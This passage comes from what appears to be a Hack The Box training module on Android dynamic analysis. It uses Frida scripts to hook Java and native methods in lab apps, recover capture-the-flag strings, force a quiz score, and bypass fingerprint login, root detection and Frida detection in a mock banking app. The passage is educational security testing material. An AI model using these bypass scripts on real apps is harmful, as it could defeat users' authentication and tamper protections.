2024-02-24 22:47:00 (907 KB/s) - ‘frida-server-16.1.11-android-arm64.xz’ saved [15566872/15566872]
```

Attention should also be given to selecting the correct architecture and matching Frida version. Since we've already installed Frida `16.1.11` on our host machine, it's important to use the same version for the Frida server running on the Android device. Additionally, the server binary must match the CPU architecture of the device—common architectures include `arm`, `arm64`, `x86`, and `x86_64`.  In this example, the device uses an ARM64 architecture, so we'll download `frida-server-16.1.11-android-arm64.xz`. 

Once downloaded, we'll decompress the file, rename it for convenience, push it to a world-writable directory on the device, assign execution permissions, and start the server.

```shell
sudo apt install xz-utils
unxz frida-server-16.1.11-android-arm64.xz
mv frida-server-16.1.11-android-arm64 frida-server
adb push frida-server /data/local/tmp/
adb shell chmod +x /data/local/tmp/frida-server
adb shell /data/local/tmp/frida-server &

[1] 99344
```

The output of the last command indicates the process has started and is running in the background. Issue the following command to confirm the Frida server's version.


```shell
adb shell /data/local/tmp/frida-server --version

16.1.11
```

After confirming the server version `16.1.11`, we can now install the same version of Frida client locally.

```shell
pip3 install frida-tools
pip3 install frida==16.1.11

<SNIP>
Installing collected packages: frida
  Attempting uninstall: frida
    Found existing installation: frida 16.2.1
    Uninstalling frida-16.2.1:
      Successfully uninstalled frida-16.2.1
Successfully installed frida-16.1.11
```

Now that everything is set up, issue the following command to hook the method.

```shell
frida -U -l snippet.js -f com.example.supermarket

     ____
    / _  |   Frida 16.1.11 - A world-class dynamic instrumentation toolkit
   | (_| |
    > _  |   Commands:
   /_/ |_|       help      -> Displays the help system
   . . . .       object?   -> Display information about 'object'
   . . . .       exit/quit -> Exit
   . . . .
   . . . .   More info at https://frida.re/docs/home/
   . . . .
   . . . .   Connected to Android Emulator (id=emulator-5554)
Spawned `com.example.supermarket`. Resuming main thread!
[Android Emulator::com.example.supermarket ]->
```

When the app starts, enter a random input to invoke the `onTextChanged()` method

![Supermarket app screen showing balance $50, empty basket, and a text input field.](images/module-249-065.png)

Back in our host machine's terminal, the decrypted string is displayed—indicating a successful hook of the `doFinal()` method.

```shell
frida -U -l snippet.js -f com.example.supermarket

<SNIP>
   . . . .   Connected to Android Emulator (id=emulator-5554)
Spawned `com.example.supermarket`. Resuming main thread!                
[Android Emulator::com.example.supermarket ]-> Decrypted string: HTB{Fr1d4_ho0k1ng_1ntro!}
```


# Altering Method Values
---

In the previous section, we explored how to hook the return value of a Java method using Frida. Now, we'll take it a step further by not only intercepting the return value but also modifying it before passing it back to the application. This technique is particularly useful for manipulating application behavior at runtime and observing how the app reacts to unexpected or edge-case inputs.

By altering return values dynamically, we can simulate conditions that might not occur during normal use, which can help uncover hidden vulnerabilities or logic flaws. This method enhances both the depth and effectiveness of a security assessment, while also contributing to the development of more resilient applications.

In this example, we'll use an Android Virtual Device (AVD), though the same process applies to physical or other emulated devices. Let's begin by connecting to the device via ADB and installing the application.


```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

Running the application, we see that it is a quiz game that presents the user with questions to answer within a short time limit of `10` seconds.

![QuizMaster app screen showing score 3, question 'Who painted the Mona Lisa?', answer input field, submit button, and 3 seconds remaining.](images/module-249-066.png)

When a question is answered correctly, the score increases by 1 point. If the timer expires, the message `"Time's up! Please answer faster next time."` is displayed. Given the limited time available to respond, users might attempt to find alternative methods of collecting points. Let's test the app to identify unintended ways of gaining points. We will begin by using JADX to examine the application's source code.


```shell
jadx-gui myapp.apk
```

![File explorer showing Java code for MainActivity with updateQuestion method handling quiz completion and displaying questions.](images/module-249-067.png)

The snippet above reveals the method `updateQuestion()`. 

```java
this.scoreManager.getScore() >= 10
```
This method checks whether the score is greater than `10`. If so, the message `Quiz Complete! Your final score:` is displayed, followed by the score retrieved from `this.scoreManager.getScore()` and the result of the method `h14s76()`. In other words, this message appears only when the score is sufficiently high.

While it's possible to trigger this condition by significantly increasing the score using application patching techniques, a deeper look at the code reveals another method of interest: `isAppSignatureValid()`.

![File explorer showing Java code for MainActivity with methods isAppSignatureValid and bytesToHex for signature validation.](images/module-249-068.png)

The method in question verifies the application's certificate signature. This form of anti-patching is commonly implemented in Android apps to detect tampering. While it can often be bypassed by patching the app, developers frequently add multiple, distributed checks throughout the codebase. Instead of removing all of them, we can use dynamic code instrumentation with Frida to override the method's return value at runtime.

Assuming the score is returned by the `getScore()` method, and knowing the application's package name, we can now create a JavaScript script to modify the score dynamically. Create a file named `snippets.js` and add the following content.

```js
// Use Frida's Java.perform method to safely interact with Java classes
Java.perform(function () {
  // Obtain a reference to the 'ScoreManager' class from the target app
  var ScoreManager = Java.use('com.hackthebox.myapp.ScoreManager');
  
  // Override the implementation of the 'getScore' method in the ScoreManager class
  ScoreManager.getScore.implementation = function () {
    return 12; // Always return 12, effectively forcing the score to always be greater than 10
  };
});
```

We see that `getScore()` is a method of the  `ScoreManager` class:

```java
this.scoreManager.getScore() >= 10
```

Therefore, we need to hook into the correct class in our Frida script. This means we should instantiate the class as:

```java
Java.use('com.hackthebox.myapp.ScoreManager');
```
  
Once we have the correct class reference, we can override the `getScore()` method to return a value of 12, which satisfies the condition for displaying the success message. Assuming the Frida server is already installed and running on the device, we can inject our script into the application using the following command:


```shell
frida -U -l snippet.js -f com.hackthebox.myapp                                            1m 37s ≡
     ____
    / _  |   Frida 16.1.11 - A world-class dynamic instrumentation toolkit
   | (_| |
    > _  |   Commands:
   /_/ |_|       help      -> Displays the help system
   . . . .       object?   -> Display information about 'object'
   . . . .       exit/quit -> Exit
   . . . .
   . . . .   More info at https://frida.re/docs/home/
   . . . .
   . . . .   Connected to Android Emulator 5554 (id=emulator-5554)
Spawned `com.hackthebox.myapp`. Resuming main thread!                   
[Android Emulator 5554::com.hackthebox.myapp ]->
```

![QuizMaster app screen showing score 0, final score 12, a code, answer input field, submit button, and 1 second remaining.](images/module-249-069.png)

Static analysis techniques, such as inspecting the app's source code with JADX, are one way to identify the method and class names needed to craft a script that alters values. Another option is to gather this information at runtime through code instrumentation. If the objective is simple—for example, assigning a high score in the quiz game app—it's best to start by enumerating the methods of all custom classes in the application, while excluding those from external libraries. To do this, create a file named `list_methods.js` and add the following JavaScript snippet. Each line is explained through comments placed directly above the corresponding code.

```js
// Execute the following code within the context of the Java VM
Java.perform(function () {
    // Specify the base package name of the app you're interested in
    var targetPackageName = 'com.hackthebox.myapp';

    // Enumerate all classes currently loaded by the Java VM
    Java.enumerateLoadedClasses({
        // Function called for each class found
        onMatch: function(className) {
            // Check if the class belongs to our target package
            if (className.startsWith(targetPackageName)) {
                try {
                    // Use the class name to get a reference to its Java Class object
                    var clazz = Java.use(className);
                    // Log the class name being processed
                    console.log('\n[*] Enumerating methods of class: ' + className);

                    // Get all methods declared by the class
                    var methods = clazz.class.getDeclaredMethods();
                    // Iterate over each method and log its signature
                    methods.forEach(function(method) {
                        console.log(method.toString());
                    });

                    // Clean up the reference to the Java Class object
                    clazz.$dispose();
                } catch (err) {
                    // Log any errors that occur during processing
                    console.error('Error enumerating methods of ' + className + ': ' + err.message);
                }
            }
        },
        // Function called once all classes have been processed
        onComplete: function() {
            // Log a message indicating completion of the enumeration process
            console.log('[*] Class enumeration complete');
        }
    });
});

```

Next, run the following command and wait for the app to start.

```shell
frida -U -l list_methods.js -f com.hackthebox.myapp

     ____
    / _  |   Frida 16.1.11 - A world-class dynamic instrumentation toolkit
   | (_| |
    > _  |   Commands:
   /_/ |_|       help      -> Displays the help system
   . . . .       object?   -> Display information about 'object'
   . . . .       exit/quit -> Exit
   . . . .
   . . . .   More info at https://frida.re/docs/home/
   . . . .
   . . . .   Connected to Android Emulator 5554 (id=emulator-5554)
Spawned `com.hackthebox.myapp`. Resuming main thread!                   
[Android Emulator 5554::com.hackthebox.myapp ]->

[*] Enumerating methods of class: com.hackthebox.myapp.MainActivity
<SNIP
private void com.hackthebox.myapp.MainActivity.checkAnswer()
private void com.hackthebox.myapp.MainActivity.finishQuiz()
private boolean com.hackthebox.myapp.MainActivity.isAppSignatureValid()
private void com.hackthebox.myapp.MainActivity.startTimer()
private void com.hackthebox.myapp.MainActivity.updateQuestion()
private void com.hackthebox.myapp.MainActivity.updateScoreView()
public native java.lang.String com.hackthebox.myapp.MainActivity.h14s76()
protected void com.hackthebox.myapp.MainActivity.onCreate(android.os.Bundle)

[*] Enumerating methods of class: com.hackthebox.myapp.TriviaManager
private void com.hackthebox.myapp.TriviaManager.populateQuestions()
public boolean com.hackthebox.myapp.TriviaManager.areQuestionsExhausted()
public boolean com.hackthebox.myapp.TriviaManager.checkAnswer(java.lang.String,java.lang.String)
public java.lang.String com.hackthebox.myapp.TriviaManager.getQuestion()
void com.hackthebox.myapp.TriviaManager.resetQuestions()

<SNIP>
[*] Enumerating methods of class: com.hackthebox.myapp.ScoreManager
public int com.hackthebox.myapp.ScoreManager.getScore()
public void com.hackthebox.myapp.ScoreManager.resetScore()
public void com.hackthebox.myapp.ScoreManager.updateScore(boolean)

```

The script successfully lists the three Java classes we previously identified using JADX, along with their methods. Based on its name, `getScore()` in the `ScoreManager` class appears to be the method responsible for returning the score. Our next step is to write a Frida script to modify this method's return value and assign a higher score. While dynamic enumeration offers a faster way to discover classes and methods, combining it with static analysis provides a more comprehensive and effective testing strategy.


# Hooking Native Methods
---

Native methods—written in C or C++ and compiled into machine code—are often used in Android applications for performance-critical tasks, accessing low-level system resources, or handling sensitive operations. While powerful, these methods can also introduce vulnerabilities or become targets for exploitation.

By this point, you're already familiar with the concept of hooking. In this section, we'll apply hooking specifically to native methods to observe their behavior at runtime. In parallel, we'll use static analysis to disassemble and review native libraries included in the app, allowing us to understand their logic and identify potential vulnerabilities from both dynamic and static perspectives.

We'll primarily use an Android Virtual Device (AVD) for this example, though any physical or emulated Android device will work. Let's begin by connecting to the device via ADB and installing the application.


```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

The application presents the user a riddle: `I am full and strong! What can you do about it?`.

![Angler app screen with flexed arm emoji, text 'I am full and strong! What can you do about it?', and '100%' displayed.](images/module-249-070.png)

Let's examine the application using JADX to see how it works. Reading the source code reveals the `MainActivity` class.

```shell
jadx-gui angler.apk
```

![File explorer showing Java code for MainActivity in example.angler package with onCreate method setting views and registering battery low intent.](images/module-249-071.png)


We notice that in the last line of the `onCreate()` method, a broadcast receiver, is registered dynamically:

```java
registerReceiver(this.f1756z, new IntentFilter("android.intent.action.BATTERY_LOW"));
```

Reading further into the class, we see that the inner class `a` extends `BroadcastReceiver`.

![File explorer showing Java code for a class extending BroadcastReceiver in example.angler package with onReceive method handling intents and UI updates.](images/module-249-072.png)

As discussed in previous sections, a broadcast receiver can function both as an application component and an interprocess communication (IPC) mechanism. In this case, it acts as a component that listens for a specific system broadcast: `android.intent.action.BATTERY_LOW`. When this intent is received, it influences the app's behavior depending on the device's battery status.

The receiver invokes the native method `getInfo(String str)` in the following line:

```java
str = MainActivity.this.getInfo(d.d("XDR"));
```

But only if the following condition is satisfied.

```java
if (intent.getStringExtra("Is_on").equals("yes")) {
  ...
```

This checks whether the Intent contains an Extra named `"Is_on"` with the value `"yes"`.

Since the broadcast can originate from either the system or a third-party app, we can manually trigger it using ADB. Doing so will cause the app to start and call the native method.

```shell
adb shell am broadcast -a "android.intent.action.BATTERY_LOW" --es "Is_on" "yes"

Broadcasting: Intent { act=android.intent.action.BATTERY_LOW flg=0x400000 (has extras) }
Broadcast completed: result=0
```

![Angler app screen with praying hands emoji, text 'Please don't kill me! I'll tell you where the flag is.', '1%', and 'Look me inside' button.](images/module-249-073.png)

However, this screen doesn't reveal much—just a toast message saying `"Look me inside."` To further investigate, we need to analyze the app's native code. First, decompress the APK to extract the native libraries:

```shell
unzip Angler.apk -d angler

<SNIP>
Archive:  Angler.apk
  inflating: angler/META-INF/com/android/build/gradle/app-metadata.properties  
 extracting: angler/assets/dexopt/baseline.prof  
 extracting: angler/assets/dexopt/baseline.profm  
  inflating: angler/classes.dex      
  inflating: angler/lib/arm64-v8a/libangler.so  
  inflating: angler/lib/armeabi-v7a/libangler.so  
  inflating: angler/lib/x86/libangler.so  
  inflating: angler/lib/x86_64/libangler.so  
  inflating: angler/AndroidManifest.xml  

```

The output confirms the presence of the library file: `angler/lib/arm64-v8a/libangler.so`. Let's examine it with Ghidra.

```shell
ghidrarun
```

Once Ghidra starts:

1. Go to `File` → `New Project`, choose a name (e.g., `Test`), and click Finish.
2. Then go to `File` → `Import File` and select `libangler.so` from `angler/lib/arm64-v8a/`.
3. Accept the default settings in the pop-ups and click OK.
4. Open the imported file by double-clicking it or clicking the green dragon icon.
5. Confirm any prompts and click `Analyze`.

After the analysis completes, navigate to the `Symbol Tree`, expand the `Functions` folder, and locate `Java_com_example_angler_MainActivity_getInfo`.

Based on the JNI naming convention, this function corresponds to the native `getInfo()` method we previously identified in the app's Java code using JADX.

![Software interface displaying disassembled code and decompiled function for Java_com_example_angler_MainActivity_getInfo with program and symbol trees.](images/module-249-075.png)

Reading the contents of the function `Java_com_example_angler_MainActivity_getInfo` in Ghidra’s Decompile window reveals that it calls two other functions: `illusion(pcVar1)` and `ne(pcVar2)`. 

Double-clicking `ne(pcVar2)` opens the corresponding code, where we find a key comparison using the `strcmp` function.

![Software interface displaying disassembled and decompiled code for libangler.so, highlighting strcmp function and conditional logic for flag message.](images/module-249-074.png)

The following line compares two strings: `param_1` and `pbVar10`.

```java
iVar9 = strcmp(param_1,(char *)pbVar10);
```

The `strcmp` function returns `0` if the two strings are equal. If this condition is met (`iVar9 == 0`), the code proceeds to construct a message string containing `You found the flag` using `std::__ndk1::basic_string<>`.

Referring back to the Java code in `MainActivity`, we saw that the `param_1` value passed to `strcmp` comes from the return value of the method `d.d("XDR")`, as used in the line:

```java
str = MainActivity.this.getInfo(d.d("XDR"));
```

To fully understand what the native function is comparing `param_1` against, we need to determine the value of `pbVar10`, the second argument passed to `strcmp`. This requires the identification of the memory address where `strcmp` is invoked during execution.

Due to runtime protection mechanisms like ASLR (Address Space Layout Randomization), we cannot determine the absolute address of `strcmp` statically in Ghidra. However, we can calculate it at runtime by adding the offset of the `strcmp` call—which we can get by hovering over the instruction in the `Listing` window—to the base address of the native library, which we'll retrieve dynamically when the app is running.

![Software interface displaying disassembled and decompiled code for libangler.so, highlighting strcmp function with offset details and conditional logic for flag message.](images/module-249-076.png)

Now that we know the offset (`44ab0h`), we can start crafting our JS script. In a file called `snippet.js`, we add the following code.

```js
// Delay execution to ensure module is loaded
setTimeout(function() {
    // Dynamically find module base address
    var libanglerBase = Module.findBaseAddress('libangler.so');
    if (!libanglerBase) {
        console.log('libangler.so module not found!');
        return;
    }

    // Calculate specific strcmp call address using offset from Ghidra
    var strcmpCallOffset = ptr('0x44ab0');
    var strcmpCallAddress = libanglerBase.add(strcmpCallOffset);

    // Attach interceptor to the specific strcmp call
    Interceptor.attach(strcmpCallAddress, {
        // Hook entering the function
        onEnter: function(args) {
            console.log('');
            console.log('Parameter 1:', Memory.readCString(args[0]));
            console.log('Parameter 1:', Memory.readCString(args[1]));
        },
        // Hook leaving the function
        onLeave: function(retval) {
            console.log('Specific strcmp call returned:', retval.toInt32());
        }
    });
}, 1000); // 1 second delay to wait for module load
```

Notice that we changed the offset from `44ab0h` to `0x44ab0`. This is due to JavaScript useing the prefix `0x` to denote hexadecimal numbers. Additionally, the `h` suffix is a notation used in some assembly or legacy languages representing hexadecimal format. 

Let's break down the script in more detail to understand what each part does.

|**Instruction**|**Description**|
|-|-|
| `setTimeout` | This delays the execution of the script by 1000 milliseconds (1 second). The delay ensures that the native module (`libangler.so`) has been fully loaded into memory before the script attempts to locate it. If we try to attach the interceptor too early, the module may not exist in memory yet, causing the script to fail. |
| `Module.findBaseAddress('libangler.so')` | Searches for the base memory address of the `libangler.so` library loaded into the target process. This base address is essential for calculating the absolute location of the target function call (`strcmp`) by adding the offset obtained from Ghidra. |
|  `ptr('0x44ab0')` | Converts the hexadecimal string `'0x44ab0'` into a `NativePointer` object. This value represents the offset within the library where the `strcmp` call is located. |
| `libanglerBase.add(strcmpCallOffset)` | Adds the offset to the base address of the library, producing the absolute address of the specific `strcmp` call that we want to hook. |
|  `Interceptor.attach(...)`  | Hooks into the calculated memory address. When this address is reached during the app's execution (i.e., when `strcmp` is called), the `onEnter` and `onLeave` callbacks defined in this section will be triggered.|
| `Memory.readCString(args[0])   Memory.readCString(args[1])` | Reads the two string arguments passed to `strcmp` from memory. These are C-style strings (null-terminated), and Frida provides this helper to read them correctly. |
| `console.log(...)` | Outputs the arguments and the return value to the terminal. This allows us to see exactly what strings are being compared and what the result of the comparison is. |


Now that we understand what the script is doing, and we already know the package name (`com.example.angler`), let's go ahead and execute it using Frida:

```shell
frida -U -l snippet.js -f com.example.angler                                                 16s ≡
     ____
    / _  |   Frida 16.1.11 - A world-class dynamic instrumentation toolkit
   | (_| |
    > _  |   Commands:
   /_/ |_|       help      -> Displays the help system
   . . . .       object?   -> Display information about 'object'
   . . . .       exit/quit -> Exit
   . . . .
   . . . .   More info at https://frida.re/docs/home/
   . . . .
   . . . .   Connected to Android Emulator (id=emulator-5554)
Spawned `com.example.angler`. Resuming main thread!                     
[Android Emulator 5554::com.example.angler ]->
```

Frida will attach and wait for the `strcmp` function to be called, so we send the broadcast again.

```shell
adb shell am broadcast -a "android.intent.action.BATTERY_LOW" --es "Is_on" "yes"

Broadcasting: Intent { act=android.intent.action.BATTERY_LOW flg=0x400000 (has extras) }
Broadcast completed: result=0
```

Once the broadcast is received, the application will automatically start and execute the native `getInfo()` method, which eventually calls `strcmp`. When this happens, the hooked function is triggered, and Frida prints the intercepted values to the terminal.

```shell


<SNIP>
   . . . .   Connected to Android Emulator (id=emulator-5554)
Spawned `com.example.angler`. Resuming main thread!                     
[Android Emulator 5554::com.example.angler ]->
Parameter 1: HTB
Parameter 1: 4854427b796f755f3472335f676f6f645f34745f6830306b316e397d
```

The hook is successful. Both parameters are printed, with the first being `HTB` and the second `4854427b796f755f3472335f676f6f645f34745f6830306b316e397d`. Based on its format and character set, we can identify with certainty that the second value is a hex-encoded string. To decode it and reveal its actual content, we'll update the script to include a conversion function that transforms hexadecimal into ASCII.

Here is the updated `snippet.js`.

```js
// Delay execution to ensure module is loaded
setTimeout(function() {
    // Dynamically find module base address
    var libanglerBase = Module.findBaseAddress('libangler.so');
    if (!libanglerBase) {
        console.log('libangler.so module not found!');
        return;
    }

    // Calculate specific strcmp call address using offset from Ghidra
    var strcmpCallOffset = ptr('0x44ab0');
    var strcmpCallAddress = libanglerBase.add(strcmpCallOffset);

    // Attach interceptor to the specific strcmp call
    Interceptor.attach(strcmpCallAddress, {
        // Hook entering the function
        onEnter: function(args) {
            var param1 = Memory.readCString(args[0]);
            var param2 = Memory.readCString(args[1]);
            var flag = hexToASCII(param2);
            console.log('');
            console.log('Parameter 1:', param1);
            console.log('Parameter 2:', flag);
        },
        // Hook leaving the function
        onLeave: function(retval) {
            console.log('Specific strcmp call returned:', retval.toInt32());
        }
    });
}, 1000); // 1 second delay to wait for module load

// Define a function to convert hexadecimal to ASCII string
function hexToASCII(hex) {
    var str = ''; // Initialize an empty string for the result
    for (var i = 0; i < hex.length; i += 2) { // Iterate over hex string two characters at a time
        var v = parseInt(hex.substr(i, 2), 16); // Convert each hex pair to decimal
        if (v) str += String.fromCharCode(v); // Convert decimal to character and append to result string
    }
    return str; // Return the resulting ASCII string
}
```

In this iteration, the function`hexToASCII(hex)` has been added, which converts the hexadecimal string to ASCII. Save the changes and run Frida once more.

```shell
frida -U -l snippet.js -f com.example.angler                                           х INT 22s ≡

<SNIP>
   . . . .   Connected to Android Emulator (id=emulator-5554)
Spawned `com.example.angler`. Resuming main thread!                     
[Android Emulator 5554::com.example.angler ]->
```

Again, we send the broadcast.

```shell
adb shell am broadcast -a "android.intent.action.BATTERY_LOW" --es "Is_on" "yes"

Broadcasting: Intent { act=android.intent.action.BATTERY_LOW flg=0x400000 (has extras) }
Broadcast completed: result=0
```

At last, the output reveals the ASCII representation of the second parameter.

```shell

<SNIP>
. . . .   Connected to Android Emulator (id=emulator-5554)
Spawned `com.example.angler`. Resuming main thread!                     
[Android Emulator 5554::com.example.angler ]->
Parameter 1: HTB
Parameter 2: HTB{h0ok1ng_n4t1v3_funct10ns!}
```


# Bypassing Detection Mechanisms
---

Another use of dynamic analysis is bypassing security mechanisms that block debugging or tampering. This section focuses on bypassing root detection, Frida detection, and biometric authentication using Frida. Root detection, which we discussed in the [Android Application Static Analysis](https://academy.hackthebox.com/module/221/section/2716) module, is a common technique used to prevent applications from running on rooted devices. By hooking into and modifying the app's root detection methods with Frida, we can alter its behavior at runtime and allow it to run on rooted devices. The same approach applies to Frida detection, which is often implemented to block instrumentation and code analysis.

This section will also cover bypassing biometric authentication, a mechanism that provides a high level of security by verifying a user's identity through physical characteristics (e.g., Face ID, fingerprint). In the following examples, we’ll demonstrate how to bypass biometric checks using dynamic code instrumentation with Frida.

To follow along, you'll need an Android Virtual Device (AVD) with the `Google APIs` system image. If you're using a physical or different emulated device, ensure that it is rooted. Let's start by connecting to the device via ADB and installing the application.


```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

Running the application, we see a banking app asking the user to log in using biometrics.

![MyBank app login screen with option to use biometrics and a login button, plus terms and conditions link.](images/module-249-080.png)

To enable and configure fingerprint authentication on the device, follow these steps:

1. Open the device and navigate to:  
   `Settings` → `Security & privacy` → `Device unlock` → `Screen lock`.
2. Choose the `PIN` option and enter `1234` as the PIN. Tap `Enter`.
3. On the following screens:
   - Re-enter the same PIN (`1234`).
   - Tap `CONFIRM`, then `DONE`.
4. Return to the `Device unlock` screen and select `Face & Fingerprint`.
5. When prompted, enter the PIN (`1234`) again and tap `Enter`.
6. Scroll to the bottom of the page and tap `I AGREE` to accept the terms.
7. On the right side of the emulator window, click the fingerprint icon in the vertical toolbar.
8. In the drop-down menu that appears, select `Fingerprint 1`.
9. Click `Emulate Fingerprint` multiple times until you see the message `Fingerprint added`.
10. Once the fingerprint is successfully added, tap `DONE`.

The device is now configured for fingerprint authentication.

![Phone screen showing fingerprint sensor prompt with options to emulate fingerprint selection.](images/module-249-079.png)

Once fingerprint authentication is enabled, try to log in to the application. Open the app, click on the fingerprint icon from the vertical menu on the right of the device once again, and then click `Emulate Fingerprint`.

![MyBank app screen with biometric login prompt, fingerprint sensor icon, and option to use account password.](images/module-249-078.png)

Unfortunately, the message `Wrong fingerprint!` is displayed.

![MyBank app screen with login button and 'Wrong fingerprint!' error message, plus terms and conditions link.](images/module-249-077.png)

Let's use JADX to read the application's source code.

```shell
jadx-gui myapp.apk
```

![File explorer showing Java code for MainActivity with biometric authentication callbacks handling success, error, and failure.](images/module-249-083.png)

The `MainActivity` class shown above reveals that the app uses the `BiometricPrompt` library for its fingerprint authentication. This is confirmed by the imported package at the top of the class: `import androidx.biometric.BiometricPrompt`.

![File explorer showing Java imports in MainActivity, including BiometricPrompt for biometric authentication.](images/module-249-082.png)

The snippet also includes the statement `if (!isAppSignatureValid())`, which suggests that the application implements anti-patching signature verification. A quick search for `biometricprompt fingerprint bypass` returns the following as the second result.

![Google search results for 'biometricprompt fingerprint bypass' showing a GitHub link to android-fingerprint-bypass repository.](images/module-249-081.png)

Let's download the script, run it using Frida, and tap `LOGIN` once the app is launches.

```shell
wget https://raw.githubusercontent.com/ax/android-fingerprint-bypass/main/fingerprint-bypass.js
frida -U -l fingerprint-bypass.js  -f com.hackthebox.myapp

     ____
    / _  |   Frida 16.1.11 - A world-class dynamic instrumentation toolkit
   | (_| |
    > _  |   Commands:
   /_/ |_|       help      -> Displays the help system
   . . . .       object?   -> Display information about 'object'
   . . . .       exit/quit -> Exit
   . . . .
   . . . .   More info at https://frida.re/docs/home/
   . . . .
   . . . .   Connected to Android Emulator (id=emulator-5554)
Spawned `com.hackthebox.myapp`. Resuming main thread!                   
[Android Emulator::com.hackthebox.myapp ]-> Hooking BiometricPrompt.authenticate()...
Hooking BiometricPrompt.authenticate2()...
Hooking FingerprintManagerCompat.authenticate()...
Hooking FingerprintManager.authenticate()...
[BiometricPrompt.BiometricPrompt()]: cancellationSignal: android.os.CancellationSignal@8d06f3a, executor: , callback: androidx.biometric.AuthenticationCallbackProvider$Api28Impl$1@37f37eb
[*] Overload number ind: 0
cryptoInst:, android.hardware.biometrics.BiometricPrompt$CryptoObject@af69948 class: android.hardware.biometrics.BiometricPrompt$CryptoObject
[BiometricPrompt.BiometricPrompt()]: callback.onAuthenticationSucceeded(NULL) called!
```

![MyBank app screen with login button and 'Rooted device detected!' message, plus terms and conditions link.](images/module-249-085.png)

The message `Authentication succeeded!` is displayed, followed by the unfortunate the message `Rooted device detected`. Notice that although the login mechanism is bypassed, the login screen is still being displayed. This is likely due to the app detecting a rooted device. Examination of the `onCreate()` method in the `MainActivtiy` class (shown in the screenshot above) reveals that the user will be transferred to the `HomeActivity` on successful login. Reading its source code in JADX, we see the following.

![File explorer showing Java code for HomeActivity with onCreate method checking app signature, root status, and Frida detection.](images/module-249-084.png)

There are two additional checks, along with the anti-patching signature check `if (!isAppSignatureValid())`. The first checks if the device is rooted, and the second checks if the Frida tool is used. Ironically, we can bypass both of these security checks using Frida. Let's open the `fingerprint-bypass.js` file that we downloaded earlier and use it to bypass the login mechanism. Add the following snippet at the end of the file:

```js
// Hook RootBeer's isRooted method
function rootBypass() {
    var RootBeer = Java.use('com.scottyab.rootbeer.RootBeer');
    RootBeer.isRooted.overload().implementation = function () {
        console.log('\nRoot detection bypassed');
        return false; // Always return false to indicate the device is not rooted
    };
}
```

This script overrides the `isRooted` method of the `RootBeer` class, forcing it to always return `false` and effectively bypassing the root detection mechanism. Next, we add the function call `rootBypass();` within the `Java.perform(function () { ... })` block to ensure it executes alongside the other hooking functions. After these changes, the code snippet within `Java.perform(function () { ... })` should appear like so:

```js
Java.perform(function () {
    //Call in try catch as Biometric prompt is supported since api 28 (Android 9)
    try { hookBiometricPrompt_authenticate(); }
    catch (error) { console.log("hookBiometricPrompt_authenticate not supported on this android version") }
    try { hookBiometricPrompt_authenticate2(); }
    catch (error) { console.log("hookBiometricPrompt_authenticate not supported on this android version") }
    try { hookFingerprintManagerCompat_authenticate(); }
    catch (error) { console.log("hookFingerprintManagerCompat_authenticate failed"); }
    try { hookFingerprintManager_authenticate(); }
    catch (error) { console.log("hookFingerprintManager_authenticate failed"); }

    rootBypass();
});
```

Save the changes, run the Frida script again, and tap the `LOGIN` button.

```shell
frida -U -l fingerprint-bypass.js  -f com.hackthebox.myapp                                   2m 3s

<SNIPT>
[*] Overload number ind: 0
cryptoInst:, android.hardware.biometrics.BiometricPrompt$CryptoObject@a14a35c class: android.hardware.biometrics.BiometricPrompt$CryptoObject
[BiometricPrompt.BiometricPrompt()]: callback.onAuthenticationSucceeded(NULL) called!

Root detection bypassed
```

Ths time, the message `Root detection bypassed` is displayed in Frida's output, but the application's message hasnow changed to `Frida detected!`.

![MyBank app screen with login button and 'Frida detected!' message, plus terms and conditions link.](images/module-249-086.png)

Let's add one more snippet of Javascript at the end of the `fingerprint-bypass.js` file to bypass the Frida detection mechanism.

```js
// Hook the isFridaDetected native method
function fridaBypass() {
    var MainActivity = Java.use('com.hackthebox.myapp.HomeActivity');
    MainActivity.isFridaDetected.implementation = function () {
        console.log('Frida detection bypassed');
        return false; // Always return false to indicate Frida is not detected
    };
}
```

Along with the correpsonding function call `fridaBypass();`. Place it within the `Java.perform(function () { ... })` block to ensure it gets executed alongside the other hooking functions. After the changes, the code snippet within `Java.perform(function () {...})` should look like this.

```js
Java.perform(function () {
    //Call in try catch as Biometric prompt is supported since api 28 (Android 9)
    try { hookBiometricPrompt_authenticate(); }
    catch (error) { console.log("hookBiometricPrompt_authenticate not supported on this android version") }
    try { hookBiometricPrompt_authenticate2(); }
    catch (error) { console.log("hookBiometricPrompt_authenticate not supported on this android version") }
    try { hookFingerprintManagerCompat_authenticate(); }
    catch (error) { console.log("hookFingerprintManagerCompat_authenticate failed"); }
    try { hookFingerprintManager_authenticate(); }
    catch (error) { console.log("hookFingerprintManager_authenticate failed"); }

    rootBypass();
    fridaBypass();
});
```

Finally, we run the script again and tap the `LOGIN` button.

```shell
frida -U -l fingerprint-bypass.js  -f com.hackthebox.myapp                                 11m 22s

<SNIPT>
[*] Overload number ind: 0
cryptoInst:, android.hardware.biometrics.BiometricPrompt$CryptoObject@8d06f3a class: android.hardware.biometrics.BiometricPrompt$CryptoObject
[BiometricPrompt.BiometricPrompt()]: callback.onAuthenticationSucceeded(NULL) called!

Root detection bypassed
Frida detection bypassed
```

This time, the message `Frida detection bypassed` is also displayed in Frida's output, indicating that this security mechanism is successfully bypassed. Looking at the application, we can also see that the login is successful, and we are provided with a user overview screen.

![MyBank app screen showing account balance with code, options to transfer money, view transactions, banking services, and recent activity list.](images/module-249-087.png)


# Authentication Token Manipulation
---

Protecting user data and ensuring secure communication between the client and server is fundamental to Android applications. A key element of this security model is the use of authentication tokens. These tokens act as digital keys, enabling users to verify their identity and securely access their data without needing to re-enter credentials for each request to the remote server. However, the very mechanism designed to protect can also become a vulnerability when implemented  incorrectly. Authentication tokens can be exploited through various methods, resulting in unauthorized access and data breaches. This is where the concept of `Authentication Token Manipulation` is introduced. In the following paragraphs, we will examine a bank application that uses tokens for various authentication functionalities. 

For this example, we'll be using an Android Virtual Device (AVD), though the process is compatible with any other Android device, physical or emulated. Let's connect to the device via ADB and install the app.

```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

When the app launches, we see that it's a bank application prompting the user to log in.

![MyBank login screen with fields for username and password, login button, 'Stay logged in' checkbox, and 'Configure IP Address' link.](images/module-249-091.png)

Navigating to the URL `http://192.168.5.13/` takes us to the bank's website.

![Web banking app preview with sections for Online Business, Business Plan, Mobile Bank, and Online Deposit, each with a brief description and links.](images/module-249-090.png)

